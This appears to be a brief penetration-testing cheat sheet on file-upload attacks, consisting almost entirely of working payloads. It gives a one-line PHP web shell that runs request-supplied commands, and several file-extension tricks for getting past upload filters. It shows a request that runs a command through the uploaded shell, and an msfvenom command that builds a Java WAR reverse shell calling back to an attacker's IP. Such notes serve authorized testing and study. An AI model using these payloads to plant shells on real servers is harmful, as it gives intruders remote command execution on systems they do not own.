# File Upload Attacks Reference
Tags: file upload, webshell, PHP shell, bypass, WAR, extension bypass

## PHP Shell
- `<?php system($_REQUEST['cmd']); ?>` saved as `shell.php`

## Extension Bypasses
- `shell.php5`, `shell.phtml`, `shell.php%00.jpg`, double extension `shell.jpg.php`

## After Upload
- `GET /uploads/shell.php?cmd=id`

## Java WAR
- `msfvenom -p java/shell_reverse_tcp LHOST=<ip> LPORT=4444 -f war > shell.war`
